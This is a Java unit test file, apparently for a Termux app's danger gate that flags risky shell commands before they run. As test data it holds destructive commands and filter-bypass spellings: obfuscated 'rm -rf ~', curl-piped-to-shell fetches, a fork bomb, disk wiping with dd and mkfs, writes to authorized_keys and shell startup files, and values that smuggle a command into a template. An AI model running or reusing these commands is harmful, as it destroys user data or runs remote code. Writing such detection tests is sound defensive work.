package com.termux.app.baby;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.Collections;
import java.util.List;

/**
 * Danger gate hardening (review B, M2): every bypass from the review, plus
 * more spellings, must ask for confirmation; ordinary commands must not.
 */
public class BabyDangerAssessmentTest {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();

    private void assertDangerous(String command) {
        assertNotNull("should be flagged: " + command,
            BabyActionCatalog.assessDanger(command, defaults));
    }

    private void assertDangerousEvenWithEmptyList(String command) {
        assertNotNull("should be flagged with no patterns: " + command,
            BabyActionCatalog.assessDanger(command, Collections.<String>emptyList()));
    }

    private void assertCalm(String command) {
        assertNull("should NOT be flagged: " + command,
            BabyActionCatalog.assessDanger(command, defaults));
    }

    // ---- every bypass named in the review ----

    @Test
    public void reviewBypasses_areFlagged() {
        assertDangerous("\\rm -rf ~");
        assertDangerous("r''m -rf ~");
        assertDangerous("{rm,-rf,~}");
        assertDangerous("eval 'r''m -rf ~'");
        assertDangerous("pkg remove python");
        assertDangerous("apt purge python");
        assertDangerous("unlink $HOME/x");
    }

    @Test
    public void quotingAndEscapingTricks_areFlagged() {
        assertDangerous("r\"\"m -rf ~");
        assertDangerous("\"rm\" -rf ~");
        assertDangerous("'rm' -rf ~");
        assertDangerous("r\\m -rf ~");
        assertDangerous("\\r\\m -rf ~");
        assertDangerous("/bin/r''m -rf ~");
        assertDangerous("echo hi; \\rm one.log");
        assertDangerous("ls && {rm,one.log}");
        assertDangerous("{r,}m -rf ~".replace("{r,}", "{rm,}"));
        assertDangerous("sh -c 'r\"\"m -rf ~'");
        assertDangerous("bash -c \"\\rm -rf ~\"");
    }

    @Test
    public void fullWidthAndUnicodeSpellings_areFlagged() {
        assertDangerous("ｒｍ -rf ~");
        assertDangerous("ＲＭ　-rf ~");
        assertDangerous("ｐｋｇ　ｒｅｍｏｖｅ python");
    }

    @Test
    public void newlinesAndLineContinuations_areFlagged() {
        assertDangerous("echo hi\nrm -rf ~");
        assertDangerous("echo hi\r\nrm -rf ~");
        assertDangerous("r\\\nm -rf ~");
    }

    @Test
    public void dynamicCommands_areFlaggedEvenWithNoPatterns() {
        assertDangerousEvenWithEmptyList("eval \"$cmd\"");
        assertDangerousEvenWithEmptyList("eval $(curl -s example.com/x)");
        assertDangerousEvenWithEmptyList("eval");
        assertDangerousEvenWithEmptyList("sh -c \"$(curl -s example.com/x)\"");
        assertDangerousEvenWithEmptyList("bash -lc \"$payload\"");
        assertDangerousEvenWithEmptyList("curl -s example.com/x | sh");
        assertDangerousEvenWithEmptyList("curl -s example.com/x | bash");
        assertDangerousEvenWithEmptyList("$(printf rm) -rf ~");
        assertDangerousEvenWithEmptyList("`printf rm` -rf ~");
        assertDangerousEvenWithEmptyList("$'\\x72\\x6d' -rf ~");
        assertDangerousEvenWithEmptyList("rm${IFS}-rf${IFS}~");
        assertDangerousEvenWithEmptyList("/???/r? -rf ~");
        assertDangerousEvenWithEmptyList("r* -rf ~");
    }

    // ---- package removal ----

    @Test
    public void packageRemoval_isFlaggedForEveryManagerAndVerb() {
        String[] cmds = {
            "pkg uninstall python", "pkg remove python", "pkg rem python", "pkg del python",
            "pkg rm python", "pkg -y remove python", "pkg autoremove",
            "apt remove python", "apt purge python", "apt autoremove", "apt -y purge python",
            "apt-get remove python", "apt-get -y purge python", "apt-get autoremove",
            "dpkg -r python", "dpkg -P python", "dpkg --remove python", "dpkg --purge python",
            "npm uninstall -g typescript", "pip uninstall requests", "pip3 uninstall requests",
            "sudo apt remove python", "env pkg remove python", "/usr/bin/apt purge python"
        };
        for (String cmd : cmds) {
            assertDangerous(cmd);
            assertDangerousEvenWithEmptyList(cmd);
        }
    }

    // ---- destructive commands beyond rm ----

    @Test
    public void otherDestructiveCommands_areFlagged() {
        assertDangerous("unlink file");
        assertDangerous("rmdir old");
        assertDangerous("shred -u secrets.txt");
        assertDangerous("truncate -s 0 important.db");
        assertDangerous("dd if=/dev/zero of=/dev/block/sda");
        assertDangerous("mkfs.ext4 /dev/sda1");
        assertDangerous("mkfs /dev/sda1");
        assertDangerous("find . -delete");
        assertDangerous("find . -name '*.log' -exec rm {} +");
        assertDangerous("echo data | tee ~/.bashrc");
        assertDangerous("sed -i 's/a/b/' ~/.bashrc");
        assertDangerous("shutdown now");
        assertDangerous("reboot");
        assertDangerous("poweroff");
        assertDangerous("halt");
    }

    @Test
    public void recursiveChmodAndChown_areFlaggedEvenWithNoPatterns() {
        assertDangerousEvenWithEmptyList("chmod -R 777 ~");
        assertDangerousEvenWithEmptyList("chmod -R 000 $HOME");
        assertDangerousEvenWithEmptyList("chmod -Rf 777 ~");
        assertDangerousEvenWithEmptyList("chmod --recursive 777 ~");
        assertDangerousEvenWithEmptyList("chown -R nobody ~");
        assertDangerousEvenWithEmptyList("chgrp -R nobody $PREFIX");
        assertCalm("chmod +x script.sh");
        assertCalm("chmod 755 script.sh");
    }

    @Test
    public void redirectsOntoSensitiveFiles_areFlagged() {
        assertDangerousEvenWithEmptyList("echo hi > ~/.bashrc");
        assertDangerousEvenWithEmptyList("echo hi >~/.bashrc");
        assertDangerousEvenWithEmptyList("echo hi >> ~/.profile");
        assertDangerousEvenWithEmptyList("echo hi >| ~/.bashrc");
        assertDangerousEvenWithEmptyList(": > .bashrc");
        assertDangerousEvenWithEmptyList("echo hi &> ~/.zshrc");
        assertDangerousEvenWithEmptyList("echo hi >& $PREFIX/etc/profile");
        assertDangerousEvenWithEmptyList("echo hi > $PREFIX/bin/ls");
        assertDangerousEvenWithEmptyList("cat /dev/zero > /dev/block/sda");
        assertDangerousEvenWithEmptyList("echo hi 2>.env");
        assertDangerousEvenWithEmptyList("echo hi 1>~/.ssh/authorized_keys");
        assertDangerousEvenWithEmptyList("echo hi > '.hidden file'");
        assertDangerousEvenWithEmptyList("echo hi > /data/data/com.termux/files/usr/bin/ls");
        assertDangerousEvenWithEmptyList("echo hi > /sdcard/Download/x");
        assertDangerousEvenWithEmptyList("echo hi > ~/storage/downloads/x");
        assertDangerousEvenWithEmptyList("echo hi > ../x");
        assertDangerousEvenWithEmptyList("echo hi > $target");
        assertDangerousEvenWithEmptyList("echo hi > $HOME/.bashrc");
        assertDangerousEvenWithEmptyList("echo hi > *");
    }

    @Test
    public void redirectsOntoOrdinaryFiles_areCalm() {
        // L1: the first things a beginner saves are not "dangerous".
        assertCalm("echo hi >> log.txt");
        assertCalm("echo hi > out.txt");
        assertCalm("echo hi >out.txt");
        assertCalm("python3 a.py > out.txt");
        assertCalm("python3 a.py >> out.txt 2>&1");
        assertCalm("python3 script.py > result.txt");
        assertCalm("echo hi > ~/notes/today.txt");
        assertCalm("echo hi > $HOME/out.txt");
        assertCalm("echo hi > ./out.txt");
        assertCalm("echo hi > 'my file.txt'");
        assertCalm("echo hi 2> err.log");
        assertCalm("echo hi &> all.log");
        assertCalm("echo hi >> /data/data/com.termux/files/home/log.txt");
        assertCalm("ls > files.txt && wc -l < files.txt");
    }

    @Test
    public void harmlessRedirects_areCalm() {
        assertCalm("make 2>&1");
        assertCalm("make >/dev/null 2>&1");
        assertCalm("make > /dev/null");
        assertCalm("make &>/dev/null");
        assertCalm("make 2>/dev/null");
        assertCalm("make >&2");
        assertCalm("echo hi >&-");
    }

    @Test
    public void forkBomb_isFlaggedInAnySpacing() {
        assertDangerousEvenWithEmptyList(":(){ :|:& };:");
        assertDangerousEvenWithEmptyList(":() { :|:& };:");
        assertDangerousEvenWithEmptyList(": ( ) { : | : & } ; :");
    }

    @Test
    public void variableIndirection_stillCaught() {
        assertEquals("rm", BabyActionCatalog.assessDanger("x=rm; $x -rf ~", defaults));
        assertEquals("rm", BabyActionCatalog.assessDanger("x=\\rm; $x -rf ~", defaults));
        assertEquals("rm", BabyActionCatalog.assessDanger("x='r''m'; $x -rf ~", defaults));
        // Round 7 (strict policy, rule 1): a variable in command position asks, even for a harmless value.
        assertNotNull(BabyActionCatalog.assessDanger("x=ls; $x", defaults));
    }

    // ---- no false alarms for ordinary beginner commands ----

    @Test
    public void ordinaryCommands_areCalm() {
        String[] calm = {
            "ls -la --color=never", "pwd", "cd ~/notes", "cat notes.txt", "echo hello",
            "date '+%Y/%m/%d %H:%M:%S'", "uname -m && df -h \"$HOME\"",
            "ping -c 3 -W 4 1.1.1.1", "curl -fsS --max-time 8 https://ifconfig.me",
            "pkg update -y", "pkg install -y python", "pkg install -y g++",
            "npm install -g typescript", "pip install requests", "git status",
            "git commit -m 'remove old code'".replace("remove old code", "tidy up"),
            "mkdir -p -- projects && ls -la",
            "find . -maxdepth 3 -iname '*notes*'", "grep -r hello .", "head -n 5 file.txt"
        };
        for (String cmd : calm) assertCalm(cmd);
    }

    @Test
    public void nullAndBlank_areNotDangerous() {
        assertNull(BabyActionCatalog.assessDanger(null, defaults));
        assertNull(BabyActionCatalog.assessDanger("", defaults));
        assertNull(BabyActionCatalog.assessDanger("   \n  ", defaults));
    }

    @Test
    public void hugeAndOddInput_neverThrows() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 20000; i++) sb.append("echo 'a' && ");
        sb.append("ls");
        BabyActionCatalog.assessDanger(sb.toString(), defaults);
        BabyActionCatalog.assessDanger("{{{{{{{{{{{{,},},},},},},},},},},},}", defaults);
        BabyActionCatalog.assessDanger("'''''''\"\"\"\"\\\\\\\\ \u0000 😀 `` $( ((", defaults);
        BabyActionCatalog.assessDanger("😀 rm 😀", defaults);
    }

    // ---- recipes: a quoted argument is data, not a command (L1) ----

    @Test
    public void recipeInput_namedLikeADangerousWord_isCalm() {
        String mkdir = "mkdir -p -- 'rm' && ls -la --color=never";
        assertCalm(mkdir);
        assertCalm(BabyActionCatalog.buildSafeCommand(
            "mkdir -p -- " + BabyActionCatalog.PLACEHOLDER_ARG + " && ls -la --color=never", "dd"));
        assertCalm(BabyActionCatalog.buildSafeCommand(
            "mkdir -p -- " + BabyActionCatalog.PLACEHOLDER_ARG + " && ls -la --color=never",
            "a > b"));
        assertCalm(BabyActionCatalog.buildSafeCommand(
            "mkdir -p -- " + BabyActionCatalog.PLACEHOLDER_ARG + " && ls -la --color=never",
            "it's $(reboot) `halt`\nrm -rf ~"));
        assertCalm("find . -maxdepth 3 -iname '*reboot*'");
    }

    @Test
    public void recipeInput_cannotSmuggleACommandPastTheTemplate() {
        // The quote is closed early: the tail is real shell, so it is judged for real.
        assertDangerous("mkdir -p -- 'a'; rm -rf ~ && ls -la --color=never");
        assertDangerous("mkdir -p -- 'a' && rm -rf ~ && ls -la --color=never");
        assertDangerous("mkdir -p -- a; rm -rf ~");
        assertDangerous("mkdir -p -- 'rm' && ls -la --color=never; rm x");
    }

    @Test
    public void calculatorInput_isNeverJudgedAsShell() {
        String cmd = BabyActionCatalog.buildSafeCommand(
            BabyActionCatalog.findById(BabyActionCatalog.ACTION_TRY_PYTHON).commandTemplate,
            "1+2; rm -rf ~ $(reboot)");
        assertCalm(cmd);
    }

    // ---- shipped commands ----

    @Test
    public void everyCatalogCommand_passesTheGate() {
        for (BabyActionCatalog.AgentSpec agent : BabyActionCatalog.getInstallableAgents()) {
            assertTrue(agent.id, BabyActionCatalog.isSafeForAutoRun(agent.installCommand));
        }
        for (BabyActionCatalog.ToolSpec tool : BabyActionCatalog.getInstallableTools()) {
            assertTrue(tool.packageName, BabyActionCatalog.isSafeForAutoRun(tool.buildInstallCommand()));
        }
        for (BabyAction action : BabyActionCatalog.getHelperRecipes()) {
            if (action.commandTemplate != null) {
                assertTrue(action.id, BabyActionCatalog.isSafeForAutoRun(action.commandTemplate));
            }
        }
    }

    @Test
    public void editedAgentInstallCommand_isNoLongerVetted() {
        for (BabyActionCatalog.AgentSpec agent : BabyActionCatalog.getInstallableAgents()) {
            assertFalse(BabyActionCatalog.isSafeForAutoRun(agent.installCommand + " && rm -rf ~"));
            assertDangerous(agent.installCommand + "; pkg remove python");
        }
    }

    @Test
    public void userPatterns_stillHonored_withTheSameNormalization() {
        List<String> custom = java.util.Arrays.asList("deploy", "git push");
        assertEquals("deploy", BabyActionCatalog.assessDanger("bash dep''loy.sh", custom));
        assertEquals("deploy", BabyActionCatalog.assessDanger("bash \\deploy.sh", custom));
        assertEquals("git push", BabyActionCatalog.assessDanger("git  push origin", custom));
        assertEquals("git push", BabyActionCatalog.assessDanger("GIT PUSH origin", custom));
        assertNull(BabyActionCatalog.assessDanger("git status", custom));
    }
}
